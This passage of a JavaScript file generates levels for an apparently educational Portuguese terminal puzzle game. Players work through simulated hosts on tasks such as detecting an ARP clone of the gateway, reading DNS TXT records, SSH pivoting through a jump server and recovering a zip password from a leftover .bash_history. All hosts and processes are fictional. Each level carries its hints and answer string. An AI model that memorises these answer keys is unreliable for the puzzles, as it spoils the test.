        { pid: c, ppid: p, user: "op", cpu: 63.5, cmd: "espiao --enviar", respawn: true },
        { pid: p + 300, ppid: 1, user: "op", cpu: 0.0, cmd: "bash" }
      ];
      return {
        name: "Processo que Renasce", format: "PAI-PALAVRA", steps: 5, learn: ["ppid"],
        desc: "Um processo espiao envia dados. Matá-lo não resolve: ele volta com outro PID. Descubra quem o recria.",
        files: { "alerta.txt": "espiao reaparece segundos depois de encerrado." },
        env: { DICA: "PPID" },
        procs,
        hints: ["Todo processo tem um pai (PPID). Quem recria o espiao?", "ps -ef mostra PID e PPID; encerre o pai e leia o arquivo que aparece (está em Base64).", `O pai tem PID ${p}.`],
        ans: `PAI-${w}`
      };
    },
    zipPass({ w, rng }) {
      const pass = `${lower(pick(WORDS, rng)).slice(0, 4)}${rint(rng, 100, 999)}!`;
      const old = `${lower(pick(WORDS, rng)).slice(0, 4)}${rint(rng, 100, 999)}`;
      const hist = ["ls -la", "cd projetos", "cat notas.txt", `zip -P ${old} antigo.zip velho.txt`, "rm velho.txt", `zip -P ${pass} cofre.zip segredo.txt`, "rm segredo.txt", "history -c", "exit"];
      return {
        name: "Zip Trancado", format: "ZIP-PALAVRA", steps: 4, learn: ["unzip"],
        desc: "cofre.zip tem senha. SOMBRA apagou o histórico com history -c, mas esqueceu o arquivo de histórico.",
        files: {
          "cofre.zip": { zip: { pass, files: { "segredo.txt": `Palavra: ${w}` } } },
          ".bash_history": hist.join("\n")
        },
        env: { HISTFILE: "~/.bash_history" },
        hints: ["O histórico do bash fica num arquivo oculto.", "Ache a senha usada para criar cofre.zip e extraia com unzip -P <senha> cofre.zip.", "Cuidado: há duas senhas no histórico; só uma é do cofre.zip."],
        ans: `ZIP-${w}`
      };
    },
    arpSpoof({ t, w, rng }) {
      const net = `10.${t}.${rint(rng, 1, 200)}`;
      const mac = () => Array.from({ length: 6 }, () => pad2(rint(rng, 0, 255).toString(16))).join(":");
      const gwMac = mac();
      const others = otherWords([w], 4, rng).map(lower);
      const hosts = [
        { ip: `${net}.1`, names: ["gateway.lan"], mac: gwMac, ttl: 255 },
        ...others.map((o) => ({ ip: `${net}.${rint(rng, 10, 99)}`, names: [`${o}.lan`], mac: mac(), ttl: 64 })),
        { ip: `${net}.${rint(rng, 100, 250)}`, names: [`${lower(w)}.lan`], mac: gwMac, ttl: 64 }
      ];
      return {
        name: "Gêmeo do Gateway", format: "ARP-NOME", steps: 2, learn: ["arp"],
        desc: "Alguém na rede está se passando pelo gateway para espionar o tráfego. Descubra o nome da máquina impostora.",
        files: { "alerta.txt": "Possivel ataque man-in-the-middle na rede local.\nResposta: ARP-<nome da maquina, sem .lan>" },
        env: { GATEWAY: `${net}.1` },
        net: { local: { ip: `${net}.${rint(rng, 2, 9)}` }, hosts: shuffle(hosts, rng) },
        hints: ["Cada placa de rede tem um MAC único. Repetido = clone.", "arp -a mostra IP e MAC; procure outro IP com o MAC do gateway.", `O MAC do gateway é ${gwMac}.`],
        ans: `ARP-${w}`
      };
    },
    dnsTxt({ t, w, w2, rng }) {
      const dom = `${lower(w2)}.corp`;
      return {
        name: "Registro de Texto", format: "TXT-PALAVRA", steps: 2, learn: ["dns-txt"],
        desc: `A chave foi publicada no DNS de ${dom}, mas não como endereço: como texto.`,
        files: { "pista.txt": `Dominio: ${dom}\nO DNS guarda mais do que enderecos.` },
        env: { DOMINIO: dom },
        net: { hosts: [{ ip: randIp(rng, t), names: [dom], ttl: 64, txt: [`v=spf1 include:mail.${dom} ~all`, `cmdzero-chave=${b64Str(w)}`] }] },
        hints: ["Consulte registros do tipo TXT, não do tipo A.", `nslookup -type=TXT ${dom} (ou dig TXT ${dom}); a chave está em Base64.`, "Ignore o registro spf."],
        ans: `TXT-${w}`
      };
    },
    curlHeaders({ t, w, rng }) {
      const host = `api.${lower(pick(WORDS, rng))}.corp`;
      return {
        name: "Cabeçalho Escondido", format: "HEAD-PALAVRA", steps: 2, learn: ["curl-i"],
        desc: `http://${host}/ responde uma página vazia. O que importa vem antes da página, nos cabeçalhos da resposta.`,
        files: { "chamado.txt": `API: http://${host}/` },
        env: { API: `http://${host}/` },
        net: {
          hosts: [{
            ip: randIp(rng, t), names: [host], ttl: 64,
            ports: { 80: { svc: "http", banner: "HTTP/1.1 200 OK" } },
            http: { "/": "<html></html>" },
            headers: { "/": { Server: "nginx/1.24", "Content-Type": "text/html", "X-Chave": hexStr(w) } }
          }]
        },
        hints: ["curl normal mostra só o corpo da resposta.", "curl -I mostra os cabeçalhos; o valor de X-Chave está em hexadecimal.", "Use unhex no valor do cabeçalho."],
        ans: `HEAD-${w}`
      };
    },
    netSsh({ t, w, w2, rng }) {
      const host = `${lower(w2)}.dmz`;
      const user = pick(["operador", "backup", "auditor", "suporte"], rng);
      const pass = `${lower(w2).slice(0, 5)}${100 + Math.floor(rng() * 900)}`;
      return {
        name: "Acesso Remoto", format: "SSH-PALAVRA", steps: 7, learn: ["ssh"],
        desc: `Entre no servidor ${host} por SSH. As credenciais estão escondidas aqui; a resposta está escondida lá.`,
        files: { "missao.txt": `Servidor: ${host}\nAs credenciais foram guardadas num arquivo oculto.`, ".credenciais": `usuario: ${user}\nsenha (base64): ${b64Str(pass)}` },
        env: { ALVO: host },
        net: {
          hosts: [{
            ip: randIp(rng, t), names: [host], ttl: 64,
            ports: { 22: { svc: "ssh", banner: "SSH-2.0-OpenSSH_9.6" } },
            ssh: {
              users: { [user]: pass },
              files: { "boas-vindas.txt": "Servidor DMZ. Acesso monitorado.", ".flag": `FLAG (hex): ${hexStr(w)}` },
              env: { HOSTNAME: host, USER: user }
            }
          }]
        },
        hints: ["Primeiro descubra usuário e senha; a senha está codificada.", "ssh usuario@servidor pede a senha; lá dentro procure arquivos ocultos. exit volta.", `Usuário ${user}, senha ${pass}.`],
        ans: `SSH-${w}`
      };
    },
    chain3({ w, w2, rng }) {
      const f1 = `.pista${rint(rng, 10, 99)}.txt`, f2 = `.final${rint(rng, 10, 99)}.txt`;
      return {
        name: "Labirinto de Arquivos", format: "LAB-PALAVRA1-PALAVRA2", steps: 5, learn: ["trilha"],
        desc: "Uma variável aponta a primeira pista. Cada pista indica o próximo arquivo. Junte as duas palavras.",
        files: {
          "entrada.txt": "O caminho comeca no ambiente.\nResposta: LAB-PALAVRA1-PALAVRA2",
          [f1]: `Palavra 1 (hex): ${hexStr(w)}\nProximo arquivo: ${f2}`,
          [f2]: `Palavra 2 (base64): ${b64Str(w2)}`
        },
        env: { INICIO: f1 },
        hints: ["A variável INICIO diz onde começar.", "Cada palavra está num formato diferente; use a ferramenta certa para cada uma.", `Comece por ${f1}.`],
        ans: `LAB-${w}-${w2}`
      };
    },
    epochLog({ w, rng }) {
      const day = Date.UTC(2026, 10, 30) / 1000;
      const users = otherWords([w], 24, rng);
      const stamps = new Set();
      while (stamps.size < 25) stamps.add(day + rint(rng, 0, 86399));
      const sorted = [...stamps].sort((a, b) => a - b);
      const target = sorted[rint(rng, 5, 20)];
      let u = 0;
      const lines = sorted.map((s) => `${s} usuario=${s === target ? w : users[u++]} acao=${pick(["login", "copia", "apagar", "upload"], rng)}`);
      const d = new Date(target * 1000);
      const human = `2026-11-30 ${pad2(d.getUTCHours())}:${pad2(d.getUTCMinutes())}:${pad2(d.getUTCSeconds())}`;
      return {
        name: "Relógio Unix", format: "EPOCH-PALAVRA", steps: 2, learn: ["epoch"],
        desc: `O ataque foi em ${human} UTC. eventos.log usa tempo Unix (segundos desde 1970). Quem agiu nesse segundo?`,
        files: { "eventos.log": lines.join("\n") },
        env: { HORA_ATAQUE: `${human} UTC`, TZ: "UTC" },
        hints: ["Converta o horário do ataque para tempo Unix e busque o número.", `date -d "${human}" +%s mostra os segundos; depois grep no log.`, `O número começa com ${String(target).slice(0, 6)}.`],
        ans: `EPOCH-${w}`
      };
    },
    netPivot({ t, w, w2, rng }) {
      const jump = `salto-${lower(w2).slice(0, 6)}.dmz`;
      const inner = `cofre-${lower(pick(WORDS, rng)).slice(0, 6)}.interno`;
      const jumpIp = randIp(rng, t);
      const user = pick(["operador", "auditor", "suporte"], rng);
      const pass = `${lower(w2).slice(0, 4)}${1000 + Math.floor(rng() * 9000)}`;
      const k = 7 + Math.floor(rng() * 50);
      return {
        name: "Pivô de Rede", format: "PIVO-PALAVRA", steps: 7, learn: ["pivo"],
        desc: `O servidor ${inner} só aceita conexões vindas de ${jump}. Entre no salto por SSH e acesse o cofre a partir de lá.`,
        files: { "acesso.txt": `Servidor de salto: ${jump}\nusuario: ${user}\nsenha: ${pass}` },
        env: { SALTO: jump },
        net: {
          hosts: [
            {
              ip: jumpIp, names: [jump], ttl: 64,
              ports: { 22: { svc: "ssh", banner: "SSH-2.0-OpenSSH_9.6" } },
              ssh: {
                users: { [user]: pass },
                files: { "notas.txt": `Painel do cofre: http://${inner}/\nSo funciona a partir desta maquina.` },
                env: { HOSTNAME: jump, USER: user }
              }
            },
            {
              ip: randIp(rng, t), names: [inner], ttl: 63, from: jumpIp,
              ports: { 80: { svc: "http", banner: "HTTP/1.1 200 OK" } },
              http: { "/": `<html>Cofre interno.\nchave_xor=${k}\ndados=${xorList(w, k)}</html>` }
            }
          ]
        },
        hints: ["Do seu computador o cofre não responde; só do servidor de salto.", "Entre no salto por ssh, leia as notas, use curl de lá e desfaça o XOR com a chave da página.", `A chave XOR é ${k}.`],
        ans: `PIVO-${w}`
      };
    },
    finalBoss({ t, w, rng }) {
      const host = "nucleo.cmdzero";
      const user = "orion";
      const pass = `${lower(pick(WORDS, rng)).slice(0, 5)}${rint(rng, 1000, 9999)}`;
      const pid = rint(rng, 2000, 2900);
      return {
        name: "O Núcleo", format: "NUCLEO-PALAVRA", steps: 10, learn: ["revisao"],
        desc: `Último passo. As credenciais de ORION estão em resgate.tar.gz. Entre em ${host}, derrube o processo de SOMBRA e leia a chave que ele protegia.`,
        files: {
          "resgate.tar.gz": { tar: { "resgate/usuario.txt": `usuario: ${user}`, "resgate/senha.b64": b64Str(pass) } },
          "missao.txt": `Servidor: ${host}\n1) extraia resgate.tar.gz\n2) entre por ssh\n3) derrube o processo de SOMBRA\n4) a chave final esta invertida e em ROT13`
        },
        env: { ALVO: host },
        net: {
          hosts: [{
            ip: randIp(rng, t), names: [host], ttl: 64,
            ports: { 22: { svc: "ssh", banner: "SSH-2.0-OpenSSH_9.6" } },
            ssh: {
              users: { [user]: pass },
              files: { "boas-vindas.txt": "Nucleo CMD-ZERO. SOMBRA tranca a chave enquanto estiver rodando." },
              env: { HOSTNAME: host, USER: user },
              procs: [
                { pid: 1, ppid: 0, user: "root", cpu: 0.0, cmd: "/sbin/init" },
                { pid: pid - 500, ppid: 1, user: "root", cpu: 0.1, cmd: "/usr/sbin/sshd" },
                { pid, ppid: 1, user: "sombra", cpu: 12.4, cmd: "sombra --trancar /chave",
                  onKill: { msg: "SOMBRA caiu. A chave foi destrancada: .chave_final", files: { ".chave_final": rot13Str(revStr(w)) } } },
                { pid: pid + 44, ppid: 1, user: user, cpu: 0.0, cmd: "-bash" }
              ]
            }
          }]
        },
        hints: ["Siga missao.txt em ordem: cada passo usa algo que você já aprendeu.", "tar -xf, base64 -d na senha, ssh, ps e kill lá dentro, ls -a e então rev + rot13.", `A senha decodificada é ${pass}.`],
        ans: `NUCLEO-${w}`
      };
    }
  };

  // Ordem = curva de dificuldade dentro do nível (do mais fácil ao mais difícil).
  const TIER_POOLS = {
    facil: ["envSum", "rot13", "hiddenFile", "spaceName", "seqAdd", "grepLog", "tailLast", "wcCount", "sortTop", "grepInvert", "acrostic", "whoAmI", "treeFind", "pastas", "netPing"],
    medio: ["symlink", "morse", "globParts", "binHex", "grepCase", "diffFiles", "timestamp", "netDns", "cutCsv", "findName", "uniqOnly", "traceroute", "nthLine", "tarExtract", "ttlOs"],
    dificil: ["duBig", "caesarBrute", "passwdUid0", "stringsBin", "fileType", "sedClean", "md5Find", "awkSum", "netstatRev", "trSubst", "chmodRun", "psKill", "netPort", "netCurl", "logTop"],
    mago: ["regexCode", "dnsTxt", "curlHeaders", "arpSpoof", "epochLog", "xorKnown", "cronJob", "whichPath", "triple", "zipPass", "psParent", "chain3", "netSsh", "netPivot", "finalBoss"]
  };

  function buildLevels(seed) {
    const sd = (seed >>> 0) || 1;
    const levels = {};
    TIERS.forEach((tier, t) => {
      const rng = seededRng(sd * 7 + t * 104729);
      const perm = shuffle(WORDS.map((_, k) => k), rng);
      levels[tier] = TIER_POOLS[tier].map((kind, k) => {
        const i = k + 1;
        const w = WORDS[perm[k]];
        const w2 = WORDS[perm[30 + k]];
        const lrng = seededRng(sd * 31 + 1000 * (t + 1) + i);
        const p = TYPES[kind]({ i, t, w, w2, rng: lrng });
        return {
          id: `${tier}_${i}`,
          tier,
          index: i,
          kind,
          title: `Enigma #${pad2(i)} — ${p.name}`,
          desc: p.desc,
          format: p.format,
          files: p.files,
          envVars: p.env,
          net: p.net || null,
          procs: p.procs || null,
          cron: p.cron || null,
          learn: p.learn,
          answer: p.ans,
          hints: p.hints,
          steps: p.steps
        };
      });
    });
    return levels;
  }

  root.CZLevels = {
    TIERS, PER_TIER, WORDS, TYPES, TIER_POOLS, MANUAL, buildLevels,
    caesarStr, rot13Str, revStr, hexStr, b64Str, morseEncode, morseDecode, xorList, md5
  };
})(typeof window !== "undefined" ? window : globalThis);
